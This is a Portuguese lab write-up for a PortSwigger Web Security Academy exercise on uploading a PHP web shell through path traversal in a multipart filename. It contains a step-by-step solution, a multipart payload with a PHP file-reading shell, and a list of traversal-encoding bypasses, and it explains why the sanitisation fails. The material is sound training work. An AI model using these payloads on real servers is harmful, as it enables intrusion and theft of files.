# Lab 03 — Web Shell Upload via Path Traversal

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal  
**Categoria:** File Upload

## Objetivo

Usar path traversal no parâmetro `filename` do upload para salvar um web shell fora do diretório restrito, em um local onde o servidor executa PHP.

## Vulnerabilidade

O servidor bloqueia execução de PHP no diretório `/files/avatars/`, mas não sanitiza corretamente o parâmetro `filename` do formulário multipart. Ao injetar `../` (ou sua forma URL-encoded `..%2f`), o arquivo é salvo em um diretório pai onde a execução PHP é permitida.

## Passos para resolver

1. Faça login com `wiener:peter`
2. Tente upload normal de `shell.php` — o servidor aceita o arquivo mas não o executa (retorna o código PHP como texto puro)
3. Intercepte a requisição de upload no Burp
4. No parâmetro `filename`, tente primeiro `../shell.php` — o servidor pode sanitizar diretamente
5. Se sanitizar, use URL encoding: mude o nome para `..%2fshell.php`
   - O servidor decodifica `%2f` para `/` **depois** da sanitização
6. Envie a requisição com o payload abaixo
7. O arquivo é salvo em `/files/shell.php` (um nível acima de `avatars/`)
8. Acesse `GET /files/shell.php` para executar e obter o segredo

## Payload / Arquivo malicioso

Requisição multipart com filename manipulado:

```
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
Content-Type: application/octet-stream

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Variações de bypass de path traversal para testar:

```
../shell.php
..%2fshell.php
..%252fshell.php   (double URL encoding)
....//shell.php    (alternativo se remover ../)
```

## Por que funciona

A sanitização remove `../` da string **antes** de decodificar o URL encoding. Ao usar `..%2f`, a verificação vê `..%2f` (sem `../` literal) e aprova. Em seguida, o servidor decodifica `%2f` → `/`, resultando em `../shell.php` no sistema de arquivos. O diretório pai `/files/` não tem a restrição de execução PHP presente em `/files/avatars/`, então o PHP é executado normalmente.
